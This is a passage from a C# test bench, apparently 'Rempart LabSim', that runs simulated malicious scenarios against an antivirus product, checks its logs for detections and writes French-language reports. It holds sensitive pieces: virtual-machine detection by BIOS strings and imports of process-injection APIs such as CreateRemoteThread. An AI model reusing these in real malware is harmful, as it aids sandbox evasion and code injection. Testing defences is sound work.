                clean++;
            }

            csv.Append($"{Path.GetRelativePath(folder, file)};{r.Verdict};{r.Score};{r.ThreatName}\r\n");
        }

        int scanned = Math.Max(1, files.Count - errors);
        string summary = $"{files.Count} fichiers en {sw.Elapsed.TotalSeconds:F0} s — malveillants : {malicious} ({100.0 * malicious / scanned:F1} %), " +
                         $"suspects : {suspicious} ({100.0 * suspicious / scanned:F1} %), non détectés : {clean} ({100.0 * clean / scanned:F1} %), erreurs : {errors}";
        Console.WriteLine(summary);
        string dir = ResultsDirectory();
        string path = Path.Combine(dir, $"bench-{DateTime.Now:yyyyMMdd-HHmmss}.csv");
        File.WriteAllText(path, csv.ToString(), Encoding.UTF8);
        File.WriteAllText(Path.ChangeExtension(path, ".txt"), summary + Environment.NewLine, Encoding.UTF8);
        Console.WriteLine("Détail : " + path);
        return 0;
    }

    // ================================================================== Rapport

    internal static string ResultsDirectory()
    {
        // Série complète (tout-tester.ps1) : le rapport rejoint le dossier commun de la série.
        if (Environment.GetEnvironmentVariable("REMPART_LAB_OUT") is { Length: > 0 } forced)
        {
            try
            {
                Directory.CreateDirectory(forced);
                return forced;
            }
            catch
            {
                // dossier impossible à créer : emplacements habituels
            }
        }

        foreach (string candidate in new[] { @"S:\", @"\\VBoxSvr\RempartResults" })
        {
            try
            {
                if (Directory.Exists(candidate))
                {
                    string probe = Path.Combine(candidate, ".rempart-probe");
                    File.WriteAllText(probe, "");
                    File.Delete(probe);
                    return candidate;
                }
            }
            catch
            {
                // non inscriptible : candidat suivant
            }
        }

        string local = Path.Combine(BaseDir, "results");
        Directory.CreateDirectory(local);
        return local;
    }

    private static string WriteReport(bool final)
    {
        string dir = ResultsDirectory();
        string stamp = RunStamp;
        var sb = new StringBuilder();
        sb.AppendLine($"Rempart LabSim — {DateTime.Now:dd/MM/yyyy HH:mm:ss} — {Environment.MachineName} — {Environment.OSVersion}");
        sb.AppendLine($"Pilote noyau : {_driverState ?? "non vérifié"}");
        sb.AppendLine(final ? "Série complète." : $"Série EN COURS (ou interrompue) : {Results.Count}/13 scénarios exécutés.");
        sb.AppendLine();
        foreach (var r in Results)
        {
            sb.AppendLine($"{r.Status,-7} {r.Id,-17} {(r.Seconds is double s ? $"{s,6:F2} s" : "        ")}  {r.Name} — {r.Detail}");
        }

        sb.AppendLine();
        sb.AppendLine($"Bilan : {Results.Count(r => r.Status == "RÉUSSI")}/{Results.Count} réussis, {Results.Count(r => r.Status == "ÉCHEC")} échec(s), {Results.Count(r => r.Status == "IGNORÉ")} ignoré(s).");
        string txt = Path.Combine(dir, $"rapport-{stamp}.txt");
        File.WriteAllText(txt, sb.ToString(), Encoding.UTF8);
        File.WriteAllText(Path.Combine(dir, $"rapport-{stamp}.json"),
            JsonSerializer.Serialize(Results.Select(r => new { r.Id, r.Name, r.Status, r.Detail, r.Seconds }), new JsonSerializerOptions { WriteIndented = true }));
        // Journaux de Rempart (lecture autorisée aux utilisateurs) : seulement la partie écrite depuis le début de la série.
        CopyLogSince($"activity-{DateTime.UtcNow:yyyyMMdd}.jsonl", Path.Combine(dir, $"activite-{stamp}.jsonl"));
        CopyLogSince($"service-{DateTime.Now:yyyyMMdd}.log", Path.Combine(dir, $"service-{stamp}.log"));
        return txt;
    }

    private static void CopyLogSince(string fileName, string destination)
    {
        try
        {
            string source = Path.Combine(RempartPaths.Logs, fileName);
            if (!File.Exists(source))
            {
                return;
            }

            using var fs = new FileStream(source, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete);
            using var reader = new StreamReader(fs, Encoding.UTF8);
            var kept = new StringBuilder();
            DateTime localStart = RunStartUtc.ToLocalTime().AddMinutes(-2);
            string? line;
            bool keep = false;
            while ((line = reader.ReadLine()) is not null)
            {
                if (line.StartsWith('{'))
                {
                    // journal d'activité JSONL : filtre sur l'horodatage
                    keep = line.Contains("\"timestampUtc\"") && TryReadTimestamp(line) is DateTime ts && ts >= RunStartUtc.AddMinutes(-2);
                }
                else if (line.Length > 19 && DateTime.TryParse(line[..19], out var logTime))
                {
                    keep = logTime >= localStart; // journal technique : « 2026-11-28 14:03:22.123 [INFO] ... »
                }

                if (keep)
                {
                    kept.AppendLine(line);
                }
            }

            File.WriteAllText(destination, kept.ToString(), Encoding.UTF8);
        }
        catch
        {
            // non bloquant
        }
    }

    private static DateTime? TryReadTimestamp(string jsonLine)
    {
        try
        {
            using var doc = JsonDocument.Parse(jsonLine);
            return doc.RootElement.TryGetProperty("timestampUtc", out var ts) ? ts.GetDateTime().ToUniversalTime() : null;
        }
        catch
        {
            return null;
        }
    }

    // ================================================================== Outils

    private static string? FindActivity(DateTime sinceUtc, string contains)
    {
        foreach (var e in ActivitySince(sinceUtc))
        {
            string title = e.TryGetProperty("title", out var t) ? t.GetString() ?? "" : "";
            if (title.Contains(contains, StringComparison.OrdinalIgnoreCase))
            {
                return title;
            }
        }

        return null;
    }

    private static string LastThreat()
    {
        var last = ActivitySince(DateTime.UtcNow.AddSeconds(-20))
            .LastOrDefault(e => e.TryGetProperty("severity", out var s) && s.GetString() is "High" or "Critical" or "Medium");
        if (last.ValueKind == JsonValueKind.Undefined)
        {
            return "réaction de Rempart";
        }

        string threat = last.TryGetProperty("threatName", out var th) ? th.GetString() ?? "" : "";
        return string.IsNullOrEmpty(threat) ? last.GetProperty("title").GetString() ?? "" : threat;
    }

    internal static List<JsonElement> ActivitySince(DateTime sinceUtc)
    {
        var list = new List<JsonElement>();
        try
        {
            string file = Path.Combine(RempartPaths.Logs, $"activity-{DateTime.UtcNow:yyyyMMdd}.jsonl");
            if (!File.Exists(file))
            {
                return list;
            }

            using var fs = new FileStream(file, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete);
            using var reader = new StreamReader(fs, Encoding.UTF8);
            string? line;
            while ((line = reader.ReadLine()) is not null)
            {
                try
                {
                    var e = JsonDocument.Parse(line).RootElement.Clone();
                    if (e.TryGetProperty("timestampUtc", out var ts) && ts.GetDateTime().ToUniversalTime() >= sinceUtc)
                    {
                        list.Add(e);
                    }
                }
                catch
                {
                    // ligne incomplète
                }
            }
        }
        catch
        {
            // journal indisponible
        }

        return list;
    }

    private static double? WaitFor(Func<bool> condition, int timeoutSeconds)
    {
        var sw = Stopwatch.StartNew();
        while (sw.Elapsed.TotalSeconds < timeoutSeconds)
        {
            if (condition())
            {
                return sw.Elapsed.TotalSeconds;
            }

            Thread.Sleep(50);
        }

        return null;
    }

    private static Process Start(string file, string arguments)
    {
        var sw = Stopwatch.StartNew();
        try
        {
            return Process.Start(new ProcessStartInfo(file, arguments) { UseShellExecute = false, CreateNoWindow = true })
                   ?? throw new InvalidOperationException("Lancement impossible : " + file);
        }
        catch (Win32Exception ex) when (ex.NativeErrorCode == 5)
        {
            // ERROR_ACCESS_DENIED à la création : refus du pilote noyau (PsSetCreateProcessNotifyRoutineEx).
            throw new BlockedBeforeLaunchException(file, sw.Elapsed.TotalSeconds);
        }
    }

    /// <summary>
    /// Les comportements « malveillants » s'exécutent depuis une COPIE du banc d'essai : Rempart peut légitimement mettre
    /// en quarantaine l'image d'un processus détecté, sans que le banc d'essai principal disparaisse avec elle.
    /// </summary>
    private static Process StartChild(params string[] args)
    {
        string childDir = Path.Combine(BaseDir, "enfant");
        string child = Path.Combine(childDir, "Rempart.LabSim.Enfant.exe");
        if (!File.Exists(child))
        {
            Directory.CreateDirectory(childDir);
            File.Copy(Environment.ProcessPath!, child, overwrite: true);
            Thread.Sleep(1500); // laisse la protection temps réel analyser la copie avant son lancement
        }

        return Start(child, "child " + string.Join(' ', args.Select(a => $"\"{a}\"")));
    }

    /// <summary>Le banc d'essai est-il dans les exclusions de Rempart ? (après un clic sur « Autoriser » dans une alerte)</summary>
    private static string? ExclusionWarning()
    {
        try
        {
            if (!File.Exists(RempartPaths.ExclusionsFile))
            {
                return null;
            }

            string json = File.ReadAllText(RempartPaths.ExclusionsFile);
            if (json.Contains("Rempart.LabSim.Enfant", StringComparison.OrdinalIgnoreCase) ||
                json.Contains(@"RempartLab\\LabSim\\*", StringComparison.OrdinalIgnoreCase))
            {
                return "la copie des scénarios (Rempart.LabSim.Enfant.exe) est dans les EXCLUSIONS de Rempart : les scénarios " +
                       "comportementaux ne seront pas détectés. Retirez-la : Rempart > Exclusions et règles, puis relancez.";
            }

            return json.Contains("Rempart.LabSim", StringComparison.OrdinalIgnoreCase)
                ? "Rempart.LabSim.exe est dans les exclusions de Rempart (sans effet sur les scénarios, lancés depuis une copie). " +
                  "Vous pouvez retirer cette exclusion : Rempart > Exclusions et règles."
                : null;
        }
        catch
        {
            return null;
        }
    }

    internal static bool IsSuspended(Process p)
    {
        try
        {
            p.Refresh();
            if (p.HasExited || p.Threads.Count == 0)
            {
                return false;
            }

            foreach (ProcessThread t in p.Threads)
            {
                if (t.ThreadState != System.Diagnostics.ThreadState.Wait || t.WaitReason != ThreadWaitReason.Suspended)
                {
                    return false;
                }
            }

            return true;
        }
        catch
        {
            return false;
        }
    }

    internal static void Kill(Process p)
    {
        try
        {
            if (!p.HasExited)
            {
                p.Kill(entireProcessTree: true);
            }
        }
        catch
        {
            // déjà terminé
        }
    }

    internal static string Downloads()
    {
        if (SHGetKnownFolderPath(new Guid("374DE290-123F-4565-9164-39C4925E467B"), 0, IntPtr.Zero, out string path) == 0)
        {
            return path;
        }

        return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads");
    }

    private static string Stamp() => DateTime.Now.ToString("HHmmssfff");

    internal static bool IsAdmin()
    {
        using var id = System.Security.Principal.WindowsIdentity.GetCurrent();
        return new System.Security.Principal.WindowsPrincipal(id).IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
    }

    internal static string? Option(string[] args, string name)
    {
        int i = Array.IndexOf(args, name);
        return i >= 0 && i + 1 < args.Length ? args[i + 1] : null;
    }

    private static bool IsVirtualMachine()
    {
        try
        {
            using var key = Registry.LocalMachine.OpenSubKey(@"HARDWARE\DESCRIPTION\System\BIOS");
            string text = $"{key?.GetValue("SystemManufacturer")} {key?.GetValue("SystemProductName")} {key?.GetValue("BIOSVendor")}";
            return new[] { "innotek", "VirtualBox", "VMware", "QEMU", "Virtual Machine", "Xen", "Parallels" }
                .Any(m => text.Contains(m, StringComparison.OrdinalIgnoreCase));
        }
        catch
        {
            return false;
        }
    }

    internal static void Title(string text)
    {
        Console.ForegroundColor = ConsoleColor.Cyan;
        Console.WriteLine(text);
        Console.WriteLine(new string('─', text.Length));
        Console.ResetColor();
    }

    private static void TryDelete(string path)
    {
        try
        {
            if (File.Exists(path))
            {
                File.SetAttributes(path, FileAttributes.Normal);
                File.Delete(path);
            }
        }
        catch
        {
            // ignoré
        }
    }

    private static void TryDeleteDirectory(string path)
    {
        try
        {
            if (Directory.Exists(path))
            {
                Directory.Delete(path, recursive: true);
            }
        }
        catch
        {
            // ignoré
        }
    }

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr CreateRemoteThread(IntPtr process, IntPtr attributes, uint stackSize, IntPtr start, IntPtr parameter, uint flags, out uint threadId);

    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, ExactSpelling = true)]
    private static extern IntPtr GetProcAddress(IntPtr module, string name);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
    private static extern IntPtr GetModuleHandle(string name);

    [DllImport("kernel32.dll")]
    private static extern bool CloseHandle(IntPtr handle);

    [DllImport("shell32.dll", CharSet = CharSet.Unicode)]
    private static extern int SHGetKnownFolderPath([MarshalAs(UnmanagedType.LPStruct)] Guid rfid, uint flags, IntPtr token, out string path);
}
